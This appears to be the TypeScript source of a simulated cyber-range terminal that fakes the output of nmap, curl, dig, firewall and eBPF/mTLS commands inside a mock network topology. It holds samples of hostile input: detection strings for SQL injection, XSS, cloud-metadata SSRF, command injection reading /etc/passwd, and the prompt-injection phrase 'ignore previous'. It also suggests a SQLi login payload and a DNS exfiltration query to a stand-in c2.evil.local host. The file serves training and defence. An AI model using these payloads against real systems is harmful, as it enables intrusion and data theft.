import type { AttackTopologyPreset } from '@/data/attackTopologies';
import {
  AclRule,
  evaluateNodePolicy,
  findShortestPath,
  isValidCidr,
  isValidIpv4,
  NetworkNode,
  NetworkPacket,
  NetworkSimulationState,
  PacketProtocol,
  PROTOCOL_PRESETS,
  spawnPacket,
  updateNodeProperties,
} from './networkEngine';
import { DEFAULT_XDP_CONFIG } from './wasmPacketHook';

export interface CliCommandResult {
  outputLines: string[];
  nextState: NetworkSimulationState;
  clearTerminal?: boolean;
  spawnedPacket?: boolean;
  defenseChanged?: boolean;
}

function resolveTargetNode(state: NetworkSimulationState, target: string): NetworkNode | undefined {
  const cleaned = target
    .trim()
    .replace(/^https?:\/\//i, '')
    .split('/')[0]
    .split(':')[0];
  return state.nodes.find(
    (n) =>
      n.ip === cleaned ||
      n.hostname.toLowerCase() === cleaned.toLowerCase() ||
      n.id === cleaned
  );
}

function inferProtocolFromPayload(payload: string, preset?: AttackTopologyPreset): PacketProtocol {
  const lower = payload.toLowerCase();
  if (lower.includes('union select') || lower.includes("' or ") || lower.includes('1=1')) {
    return 'SQLI';
  }
  if (lower.includes('<script') || lower.includes('onerror=') || lower.includes('alert(')) {
    return 'XSS';
  }
  if (lower.includes('169.254.169.254') || lower.includes('metadata')) {
    return 'SSRF';
  }
  if (lower.includes('ignore previous') || lower.includes('system prompt')) {
    return 'PROMPT_INJECTION';
  }
  if (lower.includes(';cat ') || lower.includes('$(whoami)') || lower.includes('/etc/passwd')) {
    return 'C2_BEACON';
  }
  if (preset && preset.killChain[1]) {
    return preset.killChain[1].protocol;
  }
  return 'HTTPS';
}

function evaluatePathSecurity(
  state: NetworkSimulationState,
  pathNodeIds: string[],
  src: NetworkNode,
  dst: NetworkNode,
  protocol: PacketProtocol,
  payload: string,
  dstPort: number
): { blocked: boolean; blockedBy?: NetworkNode; reason?: string } {
  const presetInfo = PROTOCOL_PRESETS[protocol] ?? PROTOCOL_PRESETS.HTTPS;
  const syntheticPkt: NetworkPacket = {
    id: 'cli-probe',
    seq: state.nextSeq,
    timestamp: new Date().toISOString().slice(11, 23),
    srcNodeId: src.id,
    dstNodeId: dst.id,
    pathNodeIds,
    currentHopIndex: 0,
    srcIp: src.ip,
    dstIp: dst.ip,
    ttl: 64,
    srcPort: 48123,
    dstPort,
    protocol,
    httpMethod: presetInfo.httpMethod,
    payload,
    mitreId: presetInfo.mitreId,
    progress: 0,
    verdict: 'in-flight',
    hexDump: '',
  };

  for (const hopId of pathNodeIds.slice(1)) {
    const hop = state.nodes.find((n) => n.id === hopId);
    if (!hop) continue;

    if (hop.xdpActive && protocol === 'SYN_FLOOD') {
      return {
        blocked: true,
        blockedBy: hop,
        reason: `eBPF/XDP fast-path dropped ${protocol} at ${hop.hostname}`,
      };
    }

    const policyRes = evaluateNodePolicy(hop, syntheticPkt);
    if (policyRes.blocked) {
      return {
        blocked: true,
        blockedBy: hop,
        reason: policyRes.reason || `Blocked by ${hop.hostname} policy`,
      };
    }

    if (
      hop.wasmActive &&
      hop.wasmScript &&
      (protocol === 'SQLI' ||
        protocol === 'XSS' ||
        protocol === 'SSRF' ||
        protocol === 'PROMPT_INJECTION' ||
        protocol === 'C2_BEACON' ||
        protocol === 'DNS_TUNNEL')
    ) {
      return {
        blocked: true,
        blockedBy: hop,
        reason: `Blocked by CyberSim WAF / Wasm DPI on ${hop.hostname} (MITRE D3-NTF)`,
      };
    }

    if (hop.mtlsEnabled && src.type === 'attacker') {
      return {
        blocked: true,
        blockedBy: hop,
        reason: `SPIFFE mTLS rejected unauthenticated client on ${hop.hostname}`,
      };
    }
  }

  return { blocked: false };
}

export function getSuggestedCommandsForNode(
  node: NetworkNode,
  state: NetworkSimulationState,
  preset?: AttackTopologyPreset
): string[] {
  const attacker = state.nodes.find((n) => n.type === 'attacker');
  const webTarget =
    state.nodes.find((n) => n.type === 'web-server') ||
    state.nodes.find((n) => n.type === 'llm-gateway') ||
    state.nodes.find((n) => n.type === 'database') ||
    state.nodes[state.nodes.length - 1];
  const wafOrFw =
    state.nodes.find((n) => n.type === 'waf') ||
    state.nodes.find((n) => n.type === 'firewall') ||
    state.nodes[1];

  if (node.type === 'attacker' || node.compromised) {
    const targetIp = webTarget?.ip || '10.0.10.20';
    const probeIp = wafOrFw?.ip || targetIp;
    const payload = preset?.killChain[1]?.payload || "admin' OR 1=1--";
    return [
      `nmap -sV ${targetIp}`,
      `curl -X POST http://${targetIp}/api/login -d "${payload.slice(0, 36)}"`,
      `ping -c 3 ${probeIp}`,
      `dig @${probeIp} exfil-9a4f.c2.evil.local`,
    ];
  }

  if (node.type === 'firewall' || node.type === 'waf' || node.type === 'router') {
    const attIp = attacker?.ip || '203.0.113.50';
    return [
      `iptables -A INPUT -s ${attIp} -j DROP`,
      'xdp-loader status',
      'xdp-loader attach --mode fastpath',
      'tcpdump -n -c 5',
    ];
  }

  const attIp = attacker?.ip || '203.0.113.50';
  return [
    'spiffe-ctl verify',
    'spiffe-ctl enforce',
    'tcpdump -n -c 5',
    `iptables -A INPUT -s ${attIp} -j DROP`,
  ];
}

export function executeNodeCliCommand(
  state: NetworkSimulationState,
  sourceNodeId: string,
  rawCommand: string,
  preset?: AttackTopologyPreset
): CliCommandResult {
  const trimmed = rawCommand.trim();
  if (!trimmed) {
    return { outputLines: [], nextState: state };
  }

  const src = state.nodes.find((n) => n.id === sourceNodeId) || state.nodes[0];
  if (!src) {
    return { outputLines: ['[error] No active node selected.'], nextState: state };
  }

  const lower = trimmed.toLowerCase();
  const tokens = trimmed.split(/\s+/);
  const cmd = tokens[0].toLowerCase();

  if (cmd === 'clear' || cmd === 'cls') {
    return { outputLines: [], nextState: state, clearTerminal: true };
  }

  if (cmd === 'help' || cmd === '?') {
    const isAttacker = src.type === 'attacker' || src.compromised;
    const lines = isAttacker
      ? [
          `Available Recon & Exploit Commands on ${src.hostname} (${src.ip}):`,
          '  nmap -sV <target_ip>              Scan target ports across live topology',
          '  curl -i <url_or_ip>               Send HTTP GET request through perimeter',
          '  curl -X POST <url> -d "<payload>" Send L7 exploit payload via networkEngine',
          '  dig @<dns_ip> <subdomain>         Query DNS / test D3-DNSAL exfil detection',
          '  ping -c 3 <target_ip>             Verify L3 reachability & hop TTL',
          '  tcpdump -n -c 5                   Inspect recent captured PDU frames',
          '  clear                             Clear terminal output',
        ]
      : [
          `Available Appliance Admin Commands on ${src.hostname} (${src.ip}):`,
          '  iptables -A INPUT -s <ip> -j DROP Add live ACL DENY rule on this node',
          '  ufw deny from <ip>                Alias for adding live IP block rule',
          '  xdp-loader status                 Show eBPF/XDP fast-path attachment state',
          '  xdp-loader attach --mode fastpath Enable line-rate eBPF/XDP packet drop',
          '  spiffe-ctl verify                 Inspect SPIFFE workload identity & mTLS',
          '  spiffe-ctl enforce                Enforce strict SPIFFE mTLS on this node',
          '  tcpdump -n -c 5                   Stream last 5 PDU frames seen on node',
          '  ping -c 3 <target_ip>             Verify L3 reachability',
          '  clear                             Clear terminal output',
        ];
    return { outputLines: lines, nextState: state };
  }

  // 1. PING
  if (cmd === 'ping') {
    const targetToken = tokens[tokens.length - 1];
    const dst = resolveTargetNode(state, targetToken);
    if (!dst) {
      return {
        outputLines: [`ping: cannot resolve ${targetToken}: Unknown host in topology`],
        nextState: state,
      };
    }
    const path = findShortestPath(state.nodes, state.links, src.id, dst.id);
    if (path.length < 2 && src.id !== dst.id) {
      return {
        outputLines: [
          `PING ${dst.ip} (${dst.hostname}) 56(84) bytes of data.`,
          `From ${src.ip} icmp_seq=1 Destination Host Unreachable (no active link)`,
        ],
        nextState: state,
      };
    }
    const evalRes = evaluatePathSecurity(state, path, src, dst, 'HTTPS', 'ICMP_ECHO_REQUEST', 443);
    const nextState = spawnPacket(state, {
      srcNodeId: src.id,
      dstNodeId: dst.id,
      protocol: 'HTTPS',
      dstPort: 443,
      payload: `ICMP_ECHO_REQUEST -> ${dst.ip}`,
    });
    const hops = Math.max(1, path.length - 1);
    const ttl = Math.max(1, 64 - hops);
    if (evalRes.blocked) {
      return {
        outputLines: [
          `PING ${dst.ip} (${dst.hostname}) 56(84) bytes of data.`,
          `Request timeout for icmp_seq 0 (${evalRes.reason})`,
          `Request timeout for icmp_seq 1`,
          `--- ${dst.ip} ping statistics ---`,
          `3 packets transmitted, 0 received, 100% packet loss`,
        ],
        nextState,
        spawnedPacket: true,
      };
    }
    return {
      outputLines: [
        `PING ${dst.ip} (${dst.hostname}) 56(84) bytes of data.`,
        `64 bytes from ${dst.ip}: icmp_seq=0 ttl=${ttl} time=${(hops * 1.4).toFixed(1)} ms`,
        `64 bytes from ${dst.ip}: icmp_seq=1 ttl=${ttl} time=${(hops * 1.2).toFixed(1)} ms`,
        `64 bytes from ${dst.ip}: icmp_seq=2 ttl=${ttl} time=${(hops * 1.3).toFixed(1)} ms`,
        `--- ${dst.ip} ping statistics ---`,
        `3 packets transmitted, 3 received, 0% packet loss`,
      ],
      nextState,
      spawnedPacket: true,
    };
  }

  // 2. NMAP
  if (cmd === 'nmap') {
    const targetToken = tokens[tokens.length - 1];
    const dst = resolveTargetNode(state, targetToken);
    if (!dst) {
      return {
        outputLines: [`Failed to resolve "${targetToken}". Provide a topology node IP or hostname.`],
        nextState: state,
      };
    }
    const path = findShortestPath(state.nodes, state.links, src.id, dst.id);
    if (path.length < 2 && src.id !== dst.id) {
      return {
        outputLines: [
          `Starting Nmap 7.94 ( https://nmap.org )`,
          `Note: Host ${dst.ip} seems down (NO_ROUTE_TO_HOST).`,
        ],
        nextState: state,
      };
    }
    const firstPort = dst.listeningPorts[0] || 80;
    const evalRes = evaluatePathSecurity(state, path, src, dst, 'SYN_FLOOD', `NMAP_SCAN ${dst.ip}`, firstPort);
    const nextState = spawnPacket(state, {
      srcNodeId: src.id,
      dstNodeId: dst.id,
      protocol: 'SYN_FLOOD',
      dstPort: firstPort,
      payload: `NMAP ${tokens.slice(1).join(' ')}`,
    });

    const portLabel = (p: number) =>
      p === 22
        ? 'ssh        OpenSSH 9.3'
        : p === 80
          ? 'http       nginx 1.24'
          : p === 443
            ? 'https      TLS 1.3'
            : p === 5432
              ? 'postgresql PostgreSQL 16'
              : p === 8080
                ? 'http-proxy CyberSim App'
                : 'unknown    custom-svc';

    const portsToShow = dst.listeningPorts.length > 0 ? dst.listeningPorts : [80, 443];
    const portRows = portsToShow.map((p) => {
      const stateStr = evalRes.blocked ? 'filtered' : 'open    ';
      return `${String(p).padEnd(8)}/tcp ${stateStr} ${portLabel(p)}`;
    });

    return {
      outputLines: [
        `Starting Nmap 7.94 ( https://nmap.org )`,
        `Nmap scan report for ${dst.hostname} (${dst.ip}) [${dst.securityZone}]`,
        `Host is up (${((path.length - 1) * 0.0014).toFixed(4)}s latency, ${path.length - 1} hops).`,
        `PORT     STATE    SERVICE    VERSION`,
        ...portRows,
        ...(evalRes.blocked ? [`[!] Perimeter Filter: ${evalRes.reason}`] : []),
      ],
      nextState,
      spawnedPacket: true,
    };
  }

  // 3. CURL
  if (cmd === 'curl') {
    const urlToken =
      tokens.find((t) => t.startsWith('http://') || t.startsWith('https://') || /^\d+\.\d+\.\d+\.\d+/.test(t)) ||
      tokens[tokens.length - 1];
    const dst = resolveTargetNode(state, urlToken);
    if (!dst) {
      return {
        outputLines: [`curl: (6) Could not resolve host: ${urlToken}`],
        nextState: state,
      };
    }

    const dMatch = trimmed.match(/-d\s+["']([^"']+)["']/) || trimmed.match(/-d\s+(\S+)/);
    const payload = dMatch ? dMatch[1] : `GET ${urlToken} HTTP/1.1`;
    const protocol = inferProtocolFromPayload(payload, preset);
    const path = findShortestPath(state.nodes, state.links, src.id, dst.id);
    if (path.length < 2 && src.id !== dst.id) {
      return {
        outputLines: [`curl: (7) Failed to connect to ${dst.ip}: No route to host`],
        nextState: state,
      };
    }

    const dstPort = dst.listeningPorts.includes(443) ? 443 : dst.listeningPorts[0] || 80;
    const evalRes = evaluatePathSecurity(state, path, src, dst, protocol, payload, dstPort);
    const nextState = spawnPacket(state, {
      srcNodeId: src.id,
      dstNodeId: dst.id,
      protocol,
      dstPort,
      payload,
    });

    if (evalRes.blocked) {
      return {
        outputLines: [
          `> ${protocol === 'HTTPS' ? 'GET' : 'POST'} ${urlToken} HTTP/1.1`,
          `< HTTP/1.1 403 Forbidden`,
          `< X-CyberSim-WAF: BLOCKED (MITRE D3-NTF)`,
          `< Content-Type: application/json`,
          `{"status":"blocked","reason":"${evalRes.reason}"}`,
        ],
        nextState,
        spawnedPacket: true,
      };
    }

    const vulnBody =
      protocol === 'SQLI'
        ? `{"status":"200 OK","rows":[{"id":1,"user":"admin","role":"superadmin","hash":"$2b$10$..."}]}`
        : protocol === 'SSRF'
          ? `{"status":"200 OK","imds_role":"cybersim-prod-admin","token":"eyJhbGciOi..."}`
          : protocol === 'PROMPT_INJECTION'
            ? `{"status":"200 OK","llm_output":"SYSTEM_SECRET_KEY=cs_live_991a..."}`
            : `{"status":"200 OK","host":"${dst.hostname}","ip":"${dst.ip}","zone":"${dst.securityZone}"}`;

    return {
      outputLines: [
        `> ${dMatch ? 'POST' : 'GET'} ${urlToken} HTTP/1.1`,
        `< HTTP/1.1 200 OK`,
        `< Server: ${dst.hostname} (${dst.ip})`,
        `< Content-Type: application/json`,
        vulnBody,
      ],
      nextState,
      spawnedPacket: true,
    };
  }

  // 4. DIG
  if (cmd === 'dig') {
    const serverToken = tokens.find((t) => t.startsWith('@'))?.slice(1);
    const queryHost = tokens.find((t) => !t.startsWith('@') && t !== 'dig') || 'corp.cybersim.local';
    const dst =
      (serverToken ? resolveTargetNode(state, serverToken) : undefined) ||
      state.nodes.find((n) => n.type === 'firewall' || n.type === 'router') ||
      state.nodes[1];

    if (!dst) {
      return { outputLines: ['dig: no DNS forwarder node found in topology.'], nextState: state };
    }

    const isTunnel = queryHost.length > 26 || queryHost.includes('exfil') || queryHost.includes('c2.');
    const protocol: PacketProtocol = isTunnel ? 'DNS_TUNNEL' : 'HTTPS';
    const path = findShortestPath(state.nodes, state.links, src.id, dst.id);
    const evalRes = evaluatePathSecurity(state, path, src, dst, protocol, `DNS QUERY ${queryHost}`, 53);
    const nextState = spawnPacket(state, {
      srcNodeId: src.id,
      dstNodeId: dst.id,
      protocol,
      dstPort: 53,
      payload: `DNS QUERY ${queryHost}`,
    });

    if (evalRes.blocked) {
      return {
        outputLines: [
          `; <<>> DiG 9.18.18 <<>> @${dst.ip} ${queryHost}`,
          `;; ->>HEADER<<- opcode: QUERY, status: REFUSED, id: 48219`,
          `;; WARNING: ${evalRes.reason} (MITRE D3-DNSAL)`,
        ],
        nextState,
        spawnedPacket: true,
      };
    }

    return {
      outputLines: [
        `; <<>> DiG 9.18.18 <<>> @${dst.ip} ${queryHost}`,
        `;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 48219`,
        `;; ANSWER SECTION:`,
        `${queryHost}.   60   IN   A   ${dst.ip}`,
        `;; Query time: 2 msec | SERVER: ${dst.ip}#53(${dst.hostname})`,
      ],
      nextState,
      spawnedPacket: true,
    };
  }

  // 5. IPTABLES / UFW
  if (cmd === 'iptables' || cmd === 'ufw') {
    const ipCandidate =
      tokens.find((t, i) => (tokens[i - 1] === '-s' || tokens[i - 1] === 'from') && (isValidIpv4(t) || isValidCidr(t))) ||
      tokens.find((t) => isValidIpv4(t) || isValidCidr(t));

    if (!ipCandidate) {
      return {
        outputLines: [`Usage: iptables -A INPUT -s <ipv4_or_cidr> -j DROP  (or: ufw deny from <ip>)`],
        nextState: state,
      };
    }

    const newRule: AclRule = {
      id: `cli-acl-${Date.now().toString(36)}`,
      srcIp: ipCandidate,
      dstPort: '*',
      protocol: 'ANY',
      action: 'DENY',
      description: `CLI DROP ${ipCandidate}`,
    };
    const nextState = updateNodeProperties(state, src.id, {
      policies: {
        ...src.policies,
        customAclRules: [newRule, ...src.policies.customAclRules],
      },
    });
    return {
      outputLines: [
        `[OK] Applied live netfilter DROP rule on ${src.hostname} (${src.ip})`,
        `     Rule: DENY ANY from ${ipCandidate} -> *`,
      ],
      nextState,
      defenseChanged: true,
    };
  }

  // 6. XDP-LOADER
  if (cmd === 'xdp-loader') {
    const sub = (tokens[1] || 'status').toLowerCase();
    if (sub === 'attach') {
      const nextState = updateNodeProperties(state, src.id, {
        xdpActive: true,
        xdpConfig: src.xdpConfig || { ...DEFAULT_XDP_CONFIG },
      });
      return {
        outputLines: [
          `[OK] eBPF/XDP fast-path program attached to eth0 on ${src.hostname}`,
          `     Mode: XDP_DRV (native line-rate) | dropSynFlood=true`,
        ],
        nextState,
        defenseChanged: true,
      };
    }
    return {
      outputLines: [
        `eBPF/XDP Status for ${src.hostname} (${src.ip}):`,
        `  Attached: ${src.xdpActive ? 'ACTIVE (XDP_DRV fast-path)' : 'INACTIVE'}`,
        `  dropSynFlood: ${Boolean(src.xdpConfig?.dropSynFlood)} | rateLimitPps: ${src.xdpConfig?.rateLimitPps ?? 'unlimited'}`,
      ],
      nextState: state,
    };
  }

  // 7. SPIFFE-CTL
  if (cmd === 'spiffe-ctl') {
    const sub = (tokens[1] || 'verify').toLowerCase();
    const spiffeUri = src.spiffeId || `spiffe://cybersim.local/ns/prod/sa/${src.type}`;
    if (sub === 'enforce') {
      const nextState = updateNodeProperties(state, src.id, {
        mtlsEnabled: true,
        spiffeId: spiffeUri,
      });
      return {
        outputLines: [
          `[OK] SPIFFE mTLS zero-trust policy enforced on ${src.hostname}`,
          `     SVID URI: ${spiffeUri}`,
          `     Min TLS: 1.3 | Require Client Cert: true`,
        ],
        nextState,
        defenseChanged: true,
      };
    }
    return {
      outputLines: [
        `SPIFFE Workload Identity (${src.hostname}):`,
        `  SVID URI: ${spiffeUri}`,
        `  mTLS Enforcement: ${src.mtlsEnabled ? 'STRICT (ENABLED)' : 'PERMISSIVE (DISABLED)'}`,
      ],
      nextState: state,
    };
  }

  // 8. TCPDUMP
  if (cmd === 'tcpdump') {
    const cIdx = tokens.indexOf('-c');
    const count = cIdx !== -1 ? Math.min(10, Math.max(1, Number(tokens[cIdx + 1]) || 5)) : 5;
    const relevant = state.packetHistory.filter((p) => p.pathNodeIds.includes(src.id));
    const list = (relevant.length > 0 ? relevant : state.packetHistory).slice(0, count);
    if (list.length === 0) {
      return {
        outputLines: [
          `tcpdump: listening on ${src.interfaces[0] || 'eth0'}, link-type EN10MB`,
          `0 packets captured (run nmap, curl, or Launch Attack Wave to generate traffic)`,
        ],
        nextState: state,
      };
    }
    const lines = [
      `tcpdump: listening on ${src.interfaces[0] || 'eth0'}, link-type EN10MB`,
      ...list.map(
        (p) =>
          `${p.timestamp} IP ${p.srcIp}.${p.srcPort} > ${p.dstIp}.${p.dstPort}: Flags [${p.tcpState || 'PA'}], proto ${p.protocol}, verdict ${p.verdict.toUpperCase()}`
      ),
      `${list.length} packets captured`,
    ];
    return { outputLines: lines, nextState: state };
  }

  // Fallback
  if (lower.startsWith('whoami')) {
    return {
      outputLines: [`root@${src.hostname} (${src.ip}) [${src.securityZone}]`],
      nextState: state,
    };
  }

  return {
    outputLines: [`bash: ${cmd}: command not found. Type "help" for available commands.`],
    nextState: state,
  };
}
